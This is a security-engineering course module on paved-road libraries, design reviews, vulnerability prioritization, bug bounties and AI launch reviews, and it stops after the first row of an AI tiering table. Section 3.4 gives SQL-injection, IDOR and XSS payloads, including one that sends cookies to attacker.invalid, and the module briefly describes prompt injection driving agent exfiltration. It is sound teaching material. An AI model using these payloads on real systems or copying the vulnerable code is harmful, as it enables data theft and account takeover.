# Module 26: Security Architecture at Scale

> Up to now you've learned to break and fix individual bugs. At a company with 2,000 engineers shipping
> 5,000 changes a day, that doesn't scale: a security team of 30 can't review every pull request, and
> every bug class you fix by hand comes back next quarter in another service. Security architecture is
> the discipline of making the **secure way the default way**: paved-road libraries that make whole bug
> classes impossible, design reviews that catch flaws while they're still cheap, vulnerability programs
> that fix the right things first, and reference architectures that new products, including LLM apps and
> agent platforms, inherit instead of reinventing. As a software engineer you already think in
> abstractions, platforms and APIs. This module teaches you to apply that thinking to risk, which is
> exactly what senior AppSec, ProdSec and AI security interviews test.

## Learning objectives

By the end of this module you will be able to:

- **Explain** how security organizations at large tech companies and AI labs are structured, what each
  team owns, and where the seams (and gaps) between them are.
- **Design** a paved-road library that removes SQL injection, XSS and IDOR as bug classes, and the guardrails
  that keep teams on it.
- **Run** a security design review end to end: intake, risk tiering, review, findings, sign-off and follow-up.
- **Write** a security design doc and actionable findings that engineers will act on.
- **Scale** threat modeling with tiers, templates and threat libraries.
- **Prioritize** vulnerabilities with CVSS, EPSS, CISA KEV and reachability, and set defensible SLAs.
- **Design** a bug bounty program, a security champions program and a risk-acceptance process.
- **Choose** metrics that measure risk reduction instead of activity.
- **Run** a launch review for an AI product, with red-team gates, eval thresholds and kill switches.
- **Draw and defend** reference architectures for a multi-tenant SaaS, an LLM app with RAG and tools, and an
  agent platform with sandboxed execution, an identity broker, a policy engine and audit.

## Prerequisites

- Modules 01 (threat modeling), 07–09 (injection, client-side, authn/z), 12 (secure SDLC), 13–15 (cloud,
  K8s, identity) and 19–22 (LLM, injection, agents, agent identity). This module synthesizes them.
- Python 3.10+ for the labs. No third-party packages.

---

## 1. Mental model: security is a product, and the customer is the engineer

As a software engineer you know that the cheapest bug to fix is the one that **can't be written**. Type
systems, memory-safe languages and well-designed APIs prevent whole classes of errors without anyone
thinking about them. Security architecture applies the same idea to vulnerabilities.

```
         Leverage of a security intervention (per engineer-hour spent by the security team)

  HIGH   ┌─────────────────────────────────────────────────────────────────────────────┐
    ▲    │ 1. Secure-by-default platforms & paved roads    (bug class can't be written) │
    │    ├─────────────────────────────────────────────────────────────────────────────┤
    │    │ 2. Guardrails: lint/CI/policy-as-code           (leaving the road is visible) │
    │    ├─────────────────────────────────────────────────────────────────────────────┤
    │    │ 3. Design review & threat modeling              (flaw caught before code)     │
    │    ├─────────────────────────────────────────────────────────────────────────────┤
    │    │ 4. Code review, SAST/DAST, pentest, bug bounty  (bug found after code)        │
    │    ├─────────────────────────────────────────────────────────────────────────────┤
    │    │ 5. Detection & response                         (bug found after exploitation)│
    ▼    └─────────────────────────────────────────────────────────────────────────────┘
  LOW        You need every layer, but a mature program spends most of its *engineering*
             effort pushing work UP this stack.
```

Three ideas organize everything in this module:

1. **Remove bug classes, not bugs.** Fixing one SQL injection is a ticket. Making raw SQL impossible
   to write on the paved road removes thousands of future tickets.
2. **Make security decisions deterministic and centralized.** Authorization in one policy engine,
   secrets in one manager, egress through one proxy, and tool calls through one gateway. Centralized
   decisions can be reviewed, tested, logged and changed in one place. That matters even more for AI
   systems, where the alternative is "the model decides".
3. **Measure risk, not activity.** "We ran 400 scans" says nothing. "92% of internet-facing services are on
   the paved road, and critical KEV vulnerabilities are fixed in a median of 3 days" says a lot.

> **Interview tip:** Senior candidates are told apart by whether they reach for *systemic* fixes. When asked
> "how would you fix this XSS?", a junior answer escapes the variable. A senior answer escapes the variable,
> asks why the framework allowed it, proposes making auto-escaping the default, and adds a lint rule for the
> escape hatch.

---

## 2. How security organizations are structured

### 2.1 The teams

Names vary between companies, but the functions are remarkably consistent.

```
                                 ┌──────────────────────┐
                                 │  CISO / Head of Sec   │──── Board / risk committee
                                 └──────────┬───────────┘
     ┌───────────────┬───────────────┬──────┴────────┬────────────────┬─────────────────┬──────────────┐
┌────┴─────┐  ┌──────┴──────┐ ┌──────┴──────┐ ┌──────┴───────┐ ┌──────┴───────┐ ┌───────┴──────┐ ┌─────┴─────┐
│ Product/ │  │ Infra/Cloud │ │ Corporate   │ │ Detection &  │ │ Offensive    │ │ AI Security  │ │ GRC &     │
│ AppSec   │  │ Security    │ │ Security    │ │ Response     │ │ Security /   │ │ (AI red team,│ │ Privacy   │
│          │  │             │ │ (CorpSec/IT)│ │ (D&R / SOC / │ │ Red Team     │ │ model/agent  │ │ eng.      │
│ design   │  │ IAM, K8s,   │ │ endpoints,  │ │ IR, threat   │ │ adversary    │ │ security,    │ │ SOC2/ISO, │
│ review,  │  │ network,    │ │ SSO/IdP,    │ │ intel)       │ │ emulation,   │ │ safety evals │ │ audits,   │
│ paved    │  │ secrets,    │ │ email, SaaS,│ │ detections,  │ │ purple team  │ │ interface)   │ │ privacy   │
│ roads,   │  │ supply chain│ │ insider     │ │ on-call, IR  │ │              │ │              │ │ reviews   │
│ bounty   │  │ build/CI    │ │ risk        │ │              │ │              │ │              │ │           │
└──────────┘  └─────────────┘ └─────────────┘ └──────────────┘ └──────────────┘ └──────────────┘ └───────────┘
       ▲                         Security Engineering / Platform (tools, data lake,                    ▲
       └──────────────────────── vuln mgmt pipeline, policy engines) often spans these ────────────────┘

 Adjacent, NOT security (but with hard boundaries to negotiate):
   Trust & Safety (abuse, fraud, content policy, misuse of the product by its legitimate users)
   AI Safety / Alignment / Responsible AI (model behaviour, harmful capabilities, policy)
   SRE / Reliability (availability incidents, change management)
```

| Team | Owns | Typical artifacts | Typical interview focus |
|---|---|---|---|
| **AppSec** | Security of code the company writes: SDLC, SAST/DAST, code review, paved-road libraries, bug bounty triage | Semgrep rules, secure libraries, review findings | Secure code review, web vulns, fixing at scale |
| **ProdSec** | Security of *products* as a whole: design review, threat models, launch reviews, product-specific architecture. At many companies AppSec ⊂ ProdSec | Design review findings, threat models, launch sign-off | Threat modeling, system design, judgment |
| **InfraSec / CloudSec** | Cloud accounts, IAM, network, Kubernetes, secrets, build systems, supply chain | Org policies (SCPs), landing zones, IaC guardrails | IAM, K8s, cloud attack paths, secrets |
| **CorpSec** | Employees' devices, IdP/SSO, email, SaaS apps, insider risk | MDM baselines, conditional access, phishing defense | Identity, endpoint, phishing-resistant MFA |
| **D&R** | Detection engineering, SOC, incident response, threat intel, forensics | Detections-as-code, playbooks, postmortems | Log sources, detection logic, IR scenarios |
| **Offensive / Red Team** | Emulating real adversaries to test controls and detections end to end | Operation reports, purple-team detection gaps | Attack chains, tradecraft, OPSEC |
| **AI Security** | Security of models, AI products and agents: prompt injection, tool abuse, model supply chain, weights protection, AI red teaming | Agent threat models, eval suites, guardrail architecture | Agent security design, injection, evals |
| **GRC / Privacy eng.** | Compliance frameworks, audits, policies, vendor risk, privacy reviews | Control matrices, DPIAs | Usually separate track |

### 2.2 Operating models

```
 CENTRALIZED                    EMBEDDED                         HUB-AND-SPOKE (most common at scale)
 ┌──────────────┐              ┌────┐ ┌────┐ ┌────┐              ┌─────────── central platform ────────────┐
 │ Security team │             │Eng │ │Eng │ │Eng │              │ paved roads, tooling, standards, D&R    │
 │ (queue)       │             │+Sec│ │+Sec│ │+Sec│              └─────┬───────────┬───────────┬───────────┘
 └──────┬───────┘              └────┘ └────┘ └────┘                ┌───┴──┐    ┌───┴──┐    ┌───┴──┐
   tickets from all orgs        security engineers report        │ BU   │    │ BU   │    │ BU   │  partner
   + consistent standards       into product orgs                │ sec  │    │ sec  │    │ sec  │  engineers
   − bottleneck, no context     + context, speed                 │ +    │    │ +    │    │ +    │  + champions
                                − inconsistent, isolated          │champ.│    │champ.│    │champ.│
```

- **Ratios.** Security-engineer-to-developer ratios vary widely. Numbers between 1:50 and 1:200 are often quoted for
  product security, and the larger the ratio, the more the program must rely on paved roads and self-service.
  Treat any specific number as a rough industry anecdote, not a benchmark.
- **Big tech** tends to have mature platform teams (safe libraries, internal policy engines, central secrets and
  identity), so ProdSec focuses on novel designs and launch reviews.
- **AI labs** add distinctive concerns: protecting **model weights** as crown jewels (insider risk, research
  cluster security, egress controls on training infrastructure), securing **research environments** that move
  fast and run untrusted code, **AI red teaming** of products and models, and a tight interface with safety and
  policy teams. Their AI security teams often sit across the boundary between security and safety.
- **Startups** have one or two security people who do everything. They should focus on the highest-leverage
  work: identity (SSO + phishing-resistant MFA), cloud guardrails, a secrets manager, dependency hygiene, and a
  paved road in the main framework.

### 2.3 Where security ends and Trust & Safety begins

This boundary causes real confusion in AI products, so be precise.

| Question | Owner | Example |
|---|---|---|
| Can an attacker make the system act **outside its intended authority**? | Security | Prompt injection makes the agent email another user's data; tenant isolation failure; tool SSRF |
| Can a legitimate user make the system produce **disallowed content or uses** within their own authority? | Trust & Safety / AI Safety | Jailbreak to get harmful instructions; generating spam; policy violations |
| Can someone **abuse the product at scale** (fraud, fake accounts, scraping)? | T&S / Anti-abuse (security partners on infrastructure) | Free-tier abuse for crypto mining; credential stuffing (shared) |
| Does the model have **dangerous capabilities**? | AI Safety / Frontier risk (security protects the weights) | Capability evals; weights exfiltration is security |

> **In production:** For a bug bounty, a "jailbreak that makes the model say a bad word" is usually out of scope
> for security (it goes to a safety channel), while "a prompt injection in a shared document makes the agent
> exfiltrate the victim's files" is squarely a security vulnerability. Write this into your program scope (§7).

---

## 3. Secure-by-default and paved roads

### 3.1 How it works

A **paved road** (Netflix's term; Google calls the approach "safe coding" or "secure-by-design
frameworks", and others say "golden path") is a supported, well-documented, *easiest* way to build
something, with security built in. The engineer gets security as a side effect of choosing the convenient option.

| Bug class | Paved road | Guardrail that keeps people on it |
|---|---|---|
| SQL injection | ORM or typed query builder; DB layer that rejects raw strings | Lint: no string-built SQL; ban direct driver imports |
| XSS | Auto-escaping, context-aware templates (React JSX, Go `html/template`, Jinja2 autoescape); Trusted Types | CSP with Trusted Types enforcement; lint for `dangerouslySetInnerHTML`, `\|safe`, `Markup(` |
| CSRF | Framework middleware on by default; SameSite=Lax cookies | Test that every state-changing route has a CSRF token or is token-auth only |
| IDOR / broken access control | Central authz: deny-by-default router, policy engine (OPA/Cedar/Zanzibar-style) | Route registration fails without an authz decision; authz coverage tests |
| SSRF | Egress proxy with allowlist; a "safe HTTP client" library that blocks private IPs post-DNS | Network policy: workloads can't reach the internet except via proxy |
| Secrets in code | Secrets manager + workload identity; SDK that fetches at runtime | Secret scanning with push protection |
| Weak crypto | High-level crypto library (Tink, libsodium) with no algorithm choices | Ban low-level primitives outside the crypto team's code |
| Deserialization | JSON/protobuf only; safe YAML loader | Lint for `pickle.loads`, `yaml.load`, `ObjectInputStream` |
| Insecure infra | Terraform modules / landing zone with encryption, logging, private by default | Policy-as-code (OPA/Conftest, SCPs) blocks public buckets |
| Prompt injection → tool abuse | Agent framework where tools run through a policy gateway with scoped credentials | Agents can't get raw credentials; gateway mandatory at the network layer |

### 3.2 How it breaks

Paved roads fail in predictable ways:

1. **Escape hatches nobody audits.** `Markup()`, `dangerouslySetInnerHTML`, `.raw()`, `# nosec`. These are
   necessary, but each one is a review hotspot. Track them as a metric.
2. **The road is worse than the dirt path.** If the safe library is slow, poorly documented or missing
   features, engineers route around it. Adoption is a product problem.
3. **Partial coverage.** The ORM is safe, but `order_by(request.args["sort"])` takes an identifier from user
   input. Identifiers and values need different treatment.
4. **Wrapper bypass.** Someone opens their own database connection, or uses a second HTTP client that skips the SSRF filter.
5. **No enforcement.** A library that's optional is a suggestion. Leaving the road must be *visible* (lint, CI,
   architecture review) even if it's sometimes allowed.

### 3.3 Vulnerable code (before the road)

From [Lab 26.A](labs/paved-road/LAB.md), a handler written the usual way:

```python
# vulnerable/app.py: three bug classes, each a separate decision the engineer got wrong
sql = f"SELECT id, title, body FROM notes WHERE owner_id = {user['id']} AND title LIKE '%{q}%'"
rows = DB.execute(sql).fetchall()                                      # SQLi

row = DB.execute("SELECT id, owner_id, title, body FROM notes WHERE id = ?", (nid,)).fetchone()
# (no check that row[1] == user["id"])                                 # IDOR
return NOTE_PAGE.format(title=row[2], body=row[3])                     # stored XSS
```

### 3.4 Exploit

```
GET /search?q=zzz' UNION SELECT id, title, body FROM notes --      -> every user's notes
POST /notes {"title":"<script>fetch('//attacker.invalid/?c='+document.cookie)</script>"}
GET /notes/<id>                                                    -> script served raw
GET /notes/2  (as alice; note 2 is bob's)                          -> 200 + bob's data
```

### 3.5 Patched code (on the road)

```python
NOTES = Table("notes", id=int, owner_id=int, title=str, body=str)

@policy("note", "read")                          # the ONE place this rule lives
def can_read_note(user, note): return note["owner_id"] == user["id"]

@router.route("GET", "/search")
@authenticated
def search(ctx):
    rows = db.fetchall(select(NOTES, NOTES.c.id, NOTES.c.title, NOTES.c.body)
                       .where((NOTES.c.owner_id == ctx.user["id"]) & NOTES.c.title.contains(ctx.arg("q"))))
    return json_response([...])

@router.route("GET", r"/notes/(?P<note_id>\d+)")
@requires("read", "note", loader=load_note)      # load + authorize before handler; 404 on deny
def show_note(ctx, note_id):
    return html_response(NOTE_PAGE.render(title=ctx.resource["title"], body=ctx.resource["body"]))
```

### 3.6 Why the patch works, and what it doesn't cover

- `Database` only accepts `Query` objects, so a raw string raises `TypeError`. Values are always bound
  parameters, and identifiers come from the static `Table` schema.
- `HtmlTemplate` escapes every value unless it's `Markup`, and `html_response` only accepts `Markup`.
- `Router.add` raises if a handler has no `_authz` attribute, so forgetting authz crashes at startup.
  Policies are deny-by-default and fail closed on exceptions.
- **Not covered:** wrong policy logic, contexts beyond HTML body and quoted attributes (JS, URL, CSS),
  `Markup()` misuse, business logic, and anyone who imports `sqlite3` directly. That's why the lab ships
  `guard/no_raw_sql.py`.

### 3.7 How to detect drift in production

- **Adoption metrics:** percentage of services/routes on the paved road; number of escape-hatch uses (trend, by team).
- **Guardrail telemetry:** lint suppressions added per week; CI policy failures overridden.
- **Runtime:** CSP violation reports (`report-to`) reveal XSS attempts and unsafe inline script; authz-deny
  logs with sequential IDs reveal IDOR probing; DB errors with SQL syntax messages reveal injection probing.

> **Pitfall:** Don't launch a paved road with a mandate and no migration help. The pattern that works:
> build it with one friendly product team, make it measurably *faster* to use than the alternative,
> automate migration (codemods), *then* add lint warnings, and only then make them blocking for new code.

---

## 4. The design review process

### 4.1 How it works: the lifecycle

```
 ┌──────────┐   ┌──────────────┐   ┌────────────┐   ┌───────────┐   ┌────────────┐   ┌──────────────┐
 │ 1.Intake │──►│ 2.Risk tier  │──►│ 3.Review   │──►│ 4.Findings│──►│ 5.Sign-off │──►│ 6.Verify &   │
 │ (form/   │   │ (auto-score  │   │ (async doc │   │ (severity,│   │ (conditions│   │  follow-up   │
 │  label)  │   │  + triage)   │   │  + meeting)│   │  owner,   │   │  for launch│   │  (tickets,   │
 └──────────┘   └──────┬───────┘   └────────────┘   │  due date)│   │  + accepted│   │  tests, pen  │
                       │                            └───────────┘   │  risks)    │   │  test, KPIs) │
                       ▼                                            └────────────┘   └──────────────┘
         Tier 0 (low): self-serve checklist, no human review
         Tier 1 (medium): async review by a champion or a security engineer, 3-day SLA
         Tier 2 (high): full review + threat model, 2-week SLA, meeting
         Tier 3 (critical: new auth, crypto, multi-tenant data, agents with write tools, payments): early
                engagement during design, pen test before launch, launch review board
```

**Risk-tiering questionnaire** (answered by the team, scored automatically):

| Question | Weight |
|---|---|
| Does it handle authentication, sessions, or credentials? | High |
| Does it introduce a new internet-facing endpoint or parser? | High |
| Does it store or process customer content / PII / payment data? | High |
| Is it multi-tenant? Does it change tenant isolation? | High |
| Does an LLM decide anything, or can an LLM call tools that change state? | High |
| Does it add a third-party vendor or data flow outside the company? | Medium |
| Does it add new IAM roles, cross-account access, or service accounts? | Medium |
| Is it a UI change only, behind existing auth, using existing APIs? | Low (subtract) |

### 4.2 Writing a security design doc

Engineers write the design doc. Security either co-writes the security section or asks for it. A good security section:

```markdown
## Security & privacy considerations
### Assets and data classification
  What's valuable (data, money movement, credentials, model weights) and how it's classified.
### Actors and trust boundaries
  Principals (end users, tenant admins, staff, services, agents) and how each is authenticated.
  A DFD with trust boundaries marked.
### Authorization model
  For each operation: who may do it, where it's enforced (which service/library), and on what attributes.
  "Enforced by the frontend" or "by the prompt" is not an answer.
### Untrusted input & parsers
  Every place external data is parsed, rendered, executed, or fed to a model.
### Secrets & keys
  What credentials exist, where they live, their lifetime, and who/what can read them.
### Threats & mitigations
  Top threats (STRIDE / attack trees / for agents: injection → tool), each with a mitigation and status.
### Logging, detection & response
  What's logged (and what's deliberately not, e.g. PII), audit trail, alerts, kill switches.
### Abuse & rate limits
### Residual risks (with owner and review date)
### Rollout plan (flags, staged rollout, rollback)
```

### 4.3 Writing findings engineers act on

A finding has: a specific title, component, severity, **impact in business terms**, a concrete attack
scenario, a recommendation specific enough to become a ticket, and (ideally) a detection idea.

```
BAD : "Consider improving input validation."
GOOD: [Critical] retrieval-service: cross-tenant data exposure.
      Top-k search runs over all tenants; tenant isolation depends on the model obeying the
      system prompt. A customer of tenant A can retrieve tenant B's KB chunks (attack: ...).
      Fix: apply a mandatory tenant_id filter derived from the authenticated session in the
      vector query; assert on results; add a cross-tenant canary test to CI.
      Launch blocker: yes.
```

### 4.4 How the process breaks

| Failure | Symptom | Fix |
|---|---|---|
| Review too late | "We launch Tuesday, can you sign off?" | Tiered intake triggered by design-doc templates and planning tools; engage at design, not at launch |
| Bottleneck | 6-week queue; teams route around security | Self-serve tiers, champions for tier 1, SLAs, more paved roads |
| Rubber stamp | Checklist reviews that never block anything | Reviewers with depth; track "findings that changed the design" |
| No follow-through | Findings never fixed | Findings become tickets with owners and due dates; launch conditions verified |
| Adversarial relationship | Teams hide designs | Security as partner; reward early engagement; offer solutions, not just "no" |

The [design review lab](labs/design-review/LAB.md) gives you a realistic design with 19 planted flaws.

> **Interview tip:** In a design-review interview, structure beats speed. Restate the system, draw the trust
> boundaries, list assets, then walk the lenses (tenancy, identity/authz, untrusted input → sinks, secrets,
> exposure, data lifecycle, operability). Prioritize: name the 2–3 launch blockers first.

---

## 5. Threat modeling at scale

Module 01 taught you to threat-model one system. At scale, the problem is that you have 800 systems and 20 people.

### 5.1 How it works

1. **Tier it** (as in §4.1). Most systems get a lightweight model; only tier-2/3 get full STRIDE plus attack trees.
2. **Templates per architecture pattern.** If 70% of services are "internal gRPC service on the mesh with
   Postgres", write the threat model *once* for the pattern (with the paved road's mitigations pre-filled).
   Teams model only the delta.
3. **Threat libraries.** A curated catalog of threats with standard mitigations, mapped to the paved road:
   "T-017 SSRF via user-supplied URL → use `safehttp` client (blocks private IPs post-resolution)".
   For AI: injection via retrieved content, tool confused deputy, data exfil via rendering, model supply
   chain, denial of wallet, and so on (Modules 20–25).
4. **Threat models as code.** Store a machine-readable model next to the code so it's reviewed in PRs and
   checked in CI:

```yaml
# threatmodel.yaml (checked in CI: every data flow crossing a boundary needs authn + authz + a threat entry)
system: assist-orchestrator
assets: [customer_pii, kb_docs, refund_capability]
flows:
  - id: f1
    from: support-widget
    to: chat-gateway
    crosses: internet->dmz
    authn: widget-session (anonymous|verified)
    data: [user_message]
  - id: f3
    from: agent-orchestrator
    to: tool-runner
    crosses: none
    authn: mtls-spiffe
    authz: policy-engine(tool, session, taint)
    data: [tool_call]
threats:
  - id: T-AI-02            # library reference: indirect prompt injection drives tools
    flows: [f3]
    mitigations: [pdp-taint-gate, hitl-for-state-change, kill-switch]
    status: mitigated
```

5. **Continuous.** Re-trigger the model when the architecture changes. A cheap way is to have the CI diff
   the `flows` list and require a security reviewer when a new boundary-crossing flow appears.

### 5.2 How it breaks

Threat models rot when they're documents rather than artifacts tied to code. They become theatre when they
list generic threats ("attacker may perform DoS") without system-specific mitigations, and they're useless
when nobody outside security can read them.

> **In production:** The most valuable output of threat modeling at scale isn't the per-system documents. It's
> the **patterns**: when 15 teams independently need "user-supplied URL fetch", that's the signal to build a
> paved-road `safehttp` client.

---

## 6. Vulnerability management

### 6.1 How it works: the pipeline

```
 Sources                       Normalize & dedupe            Prioritize                 Route & track
 ┌──────────────────┐         ┌───────────────────┐        ┌────────────────────┐     ┌──────────────────┐
 │ SCA (deps)       │──┐      │ one finding model:│        │ severity (CVSS)    │     │ owner from       │
 │ container scans  │  │      │  asset, vuln id,  │        │ x exploitability   │     │ service catalog  │
 │ SAST / DAST      │  ├─────►│  location, source │───────►│   (EPSS, KEV)      │────►│ ticket + SLA     │
 │ cloud posture    │  │      │ dedupe across     │        │ x exposure (inet?) │     │ exceptions /     │
 │ pentest / bounty │  │      │  scanners & images│        │ x reachability     │     │ risk acceptance  │
 │ red team, IR     │──┘      └───────────────────┘        │ x asset criticality│     │ verify fix       │
 └──────────────────┘                                      └────────────────────┘     └──────────────────┘
```

The hard parts are not scanning. They are **ownership** (which team owns this container image?),
**deduplication** (one CVE in a base image shows up as 4,000 findings), and **prioritization**.

### 6.2 The scoring systems, precisely

**CVSS** (Common Vulnerability Scoring System, maintained by FIRST) measures **severity**: how bad it is
*if* exploited, under generic assumptions. v3.1 base metrics:

```
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H   = 9.8 Critical
         │    │    │    │    │   └─┴───┴── Confidentiality / Integrity / Availability impact (H/L/N)
         │    │    │    │    └── Scope: Unchanged / Changed (impact beyond the vulnerable component)
         │    │    │    └── User Interaction: None / Required
         │    │    └── Privileges Required: None / Low / High
         │    └── Attack Complexity: Low / High
         └── Attack Vector: Network / Adjacent / Local / Physical
```

CVSS v4.0 (2023) splits out Attack Requirements, renames impacts to "vulnerable system" and "subsequent
system" (replacing Scope), renames the temporal group to threat (exploit maturity), adds an optional
supplemental group, and names scores by the groups used (CVSS-B, CVSS-BT, CVSS-BE, CVSS-BTE). Most vendor feeds still publish only the **base** score.

**EPSS** (Exploit Prediction Scoring System, also FIRST) estimates the **probability** that a CVE will
be exploited in the wild in the next 30 days, from a model trained on exploitation telemetry. It's a
probability (0–1) plus a percentile. Most CVEs have very low EPSS. A small fraction carry most of the risk.

**CISA KEV** (Known Exploited Vulnerabilities catalog) is a list of CVEs with **confirmed** in-the-wild
exploitation. US federal agencies have binding remediation deadlines for them. For everyone else it's the
single best "fix this now" signal.

**SSVC** (Stakeholder-Specific Vulnerability Categorization, CMU SEI/CISA) is a decision tree
(exploitation, exposure, automatable, impact) that outputs an action (Track / Track* / Attend / Act)
rather than a number. It's useful when you want explicit decisions instead of arithmetic.

> **Pitfall:** "Fix all CVSS ≥ 7 in 30 days" sounds rigorous, but a large share of published CVEs score ≥ 7,
> most will never be exploited, and many aren't reachable in your code. Teams drown, SLAs get ignored, and the
> one KEV-listed bug waits in the same queue as 900 theoretical ones.

### 6.3 Vulnerable vs. patched prioritization logic

```python
# VULNERABLE (in the sense of: produces bad outcomes)
def priority(f):
    return "P1" if f.cvss >= 9 else "P2" if f.cvss >= 7 else "P3"
```

```python
# BETTER: severity x likelihood x exposure x reachability, with KEV as an override
def priority(f) -> str:
    if f.in_kev and f.internet_exposed:
        return "P0"                                    # actively exploited + reachable from internet
    likely = f.in_kev or f.epss >= 0.10 or f.public_exploit
    if f.reachable is False:                           # proven unreachable (call-graph / runtime evidence)
        return "P4"
    if f.cvss >= 9 and likely:
        return "P0" if f.internet_exposed else "P1"
    if f.cvss >= 7 and (likely or f.internet_exposed):
        return "P1" if f.asset_tier == "crown_jewel" else "P2"
    if f.cvss >= 7:
        return "P3"
    return "P4"
```

**Why it's better:** it puts *known exploitation* and *exposure* ahead of theoretical severity, and it
uses reachability evidence (SCA call-graph analysis, runtime loaded-library data) to drop the noise.
**What it doesn't cover:** zero-days (no CVE, no EPSS), logic bugs from pentests (score them manually),
and data quality. A wrong `internet_exposed` flag breaks everything, so derive it from real network
config and the asset inventory, not from a questionnaire.

### 6.4 SLAs

| Priority | Definition (example) | Remediation SLA | Notes |
|---|---|---|---|
| P0 | KEV/active exploitation + exposed, or critical bounty with working PoC | 24–72 h (mitigate within 24 h) | Incident process; mitigation (WAF rule, feature off) counts toward containment |
| P1 | Critical/high, likely exploitable, exposed or crown jewel | 7 days | |
| P2 | High, exposed or likely | 30 days | |
| P3 | Medium / internal-only high | 90 days | |
| P4 | Low / unreachable | Best effort; bundle into upgrades | Auto-close when the base image updates |

Measure **SLA adherence** and **time-to-remediate distributions** per priority (median and p90), not totals.
Exceptions go through risk acceptance (§10). Base-image and dependency hygiene ("stay within N versions of
latest", automated update PRs) prevents more vulnerability debt than any triage process.

### 6.5 How to detect problems in the program

Signals of a failing vuln program: P0/P1 aging beyond SLA, findings without owners (asset inventory gaps),
the same CVE recurring after "fix" (fixed in the repo but not in deployed images: compare running image
digests), and exception counts growing faster than fixes.

---

## 7. Bug bounty programs

### 7.1 How it works

- **VDP (vulnerability disclosure policy):** a public way to report bugs, with safe-harbor language, but no
  payment. Every company should have one (plus `/.well-known/security.txt`, RFC 9116).
- **BBP (bug bounty program):** pays for valid findings. Private (invited researchers) first, public later.
- **Platform vs. self-run:** platforms (HackerOne, Bugcrowd, Intigriti, YesWeHack) provide researchers, triage
  and payments. Large companies often self-run with internal triage.

**What a good program defines:**

```
Scope:        in-scope assets (domains, apps, APIs, AI features), out-of-scope assets, and vuln types
              that are out of scope (e.g. self-XSS, missing headers without impact, rate limits on login,
              jailbreaks/content-policy bypasses with no security impact -> safety channel)
Rules:        no social engineering, no DoS, no accessing other users' data beyond PoC minimum,
              use test accounts, stop and report on discovering PII
Safe harbor:  explicit authorization for good-faith research within the rules (e.g., based on
              disclose.io templates); align with legal
Rewards:      table by severity x asset tier; bonuses for quality reports
SLAs:         time to first response, time to triage, time to bounty, time to fix
Disclosure:   coordinated, typically 90 days or on fix
```

**AI-specific scope guidance** (increasingly standard):
- **In scope:** prompt injection that causes *unauthorized actions or data access* (cross-user/tenant data,
  tool misuse, exfiltration), training-data or system-prompt extraction *where it reveals secrets*, model
  supply-chain issues, and auth bugs in AI features.
- **Usually out of scope for security bounties:** jailbreaks producing disallowed content, hallucinations, and
  bias. Some labs run separate safety bounty programs for specific harm categories.

### 7.2 How it breaks

Bounties fail when there's no internal capacity to *fix* (the backlog grows and researchers leave), when
triage is slow or stingy (reputation damage), when scope is unclear (disputes), and when the bounty is a
substitute for an SDLC (you're paying retail for bugs a linter would find). Duplicates and low-quality
"beg bounty" reports are a real operational cost. Budget triage time.

> **In production:** Feed every valid bounty report back into the system: root cause → is there a paved
> road gap? → variant analysis (Semgrep/CodeQL for the same pattern across the codebase) → detection. A
> bounty report is a free penetration test of your paved roads.

---

## 8. Security champions

Champions are engineers on product teams who spend a slice of their time (often 5–20%) as their team's
security point of contact.

**Program design:**
- **Selection:** volunteers with manager support. Interest beats seniority.
- **Training:** a curriculum (this book's Parts I–II make a good base), monthly sessions, and access to internal CTFs.
- **Responsibilities:** first-pass tier-1 design reviews, triage of scanner findings for their team, spreading
  paved-road adoption, being the person teammates ask.
- **Incentives:** recognition in performance reviews (get leadership to write it into career ladders), swag,
  conference budget, and a path into the security team.
- **Support:** a dedicated security partner, a champions channel, and escalation SLAs.

**How it breaks:** champions without time allocation (it's "extra" work, so it's the first thing dropped),
without authority, or without a feedback loop. Measure it: tier-1 reviews completed by champions, findings
caught pre-merge in champion teams vs. others, and champion retention.

---

## 9. Metrics that matter

| Vanity metric (activity) | Better metric (outcome / risk) |
|---|---|
| Number of scans run | % of critical assets covered by each control (SAST, SCA, EDR, logging) |
| Number of vulnerabilities found | Time-to-remediate by priority (median, p90); SLA adherence; KEV exposure window |
| Number of design reviews done | % of tier-2/3 launches reviewed *before* launch; findings that changed designs |
| Number of trainings completed | Recurrence rate of bug classes after training/paved road |
| Phishing click rate | % of workforce on phishing-resistant MFA (FIDO2/passkeys); time-to-report phishing |
| Alerts handled | Detection coverage of prioritized ATT&CK techniques (tested by purple team); MTTD/MTTR for true positives; false-positive rate per rule |
| Bounty payouts | Bounty findings per bug class (a paved-road gap map); time to fix bounty findings |
| "Security score" from a vendor | Paved-road adoption (% services, % routes); escape-hatch count trend |
| AI: number of red-team prompts | AI: attack success rate on held-out eval suites per release; % of agent tools behind policy gateway; % state-changing tools with HITL or scoped creds |

Good metrics are **ratios with denominators from an asset inventory**, **trend over time**, and **tied to a decision**
(what would we do differently if this number moved?). Watch Goodhart's law: if you reward "vulns closed", people
close tickets as "won't fix".

---

## 10. Risk acceptance

Not every risk gets fixed. Risk acceptance makes the decision **explicit, owned, time-boxed and visible**.

```
 RISK ACCEPTANCE RECORD  RA-2026-041
 Finding:        F09 Shared HS256 JWT secret across services (High)
 System/owner:   auth-service / Identity team (EM: J. Doe)
 Why not fix now: migration to ES256 + JWKS requires changes in 14 services; planned Q2
 Compensating:   secret moved to secrets manager with per-service read audit; token TTL cut 30d -> 12h;
                 alert on tokens with unknown kid / anomalous sub
 Residual risk:  compromise of any service allows session forgery for 12h windows
 Accepted by:    VP Eng (required for High), CISO informed
 Expires:        2026-06-30 (auto-reopens; re-approval needs a higher level)
 Tracking:       SEC-4412 (migration epic)
```

**Rules that make it work:** the business owner (not security) accepts the risk; the approval level scales
with severity (critical → VP/CISO); every acceptance expires; and compensating controls are verified.
Acceptances are reported to leadership as a risk register.

> **Pitfall:** Security engineers sometimes see risk acceptance as losing. It isn't. A clear, documented "no"
> from the business, with compensating controls and an expiry, beats a silent backlog item every time.

---

## 11. Security for AI product launches

AI features break two assumptions classic launch reviews rely on: **behaviour is non-deterministic**, and
**data and instructions share one channel** (Module 20). A launch process for AI products adds gates.

### 11.1 The AI launch review

```
  Design review ──► Threat model ──► Build ──► Red team + evals ──► Launch review ──► Staged rollout ──► Monitor
  (tier by        (agent-specific:            (gate: thresholds   (go/no-go board:  (kill switches,   (abuse, evals
   autonomy &      injection paths,            met on held-out     security, safety, per-tool flags,   in prod, incident
   tool power)     tool authority,             suites)             privacy, legal)   canaries)         runbook)
                   data flows)
```

**Tiering by autonomy and tool power:**

| Tier | Example | Required |
|---|---|---|
| A0: no tools, no private data | Marketing copy generator | Standard review; content-safety evals |
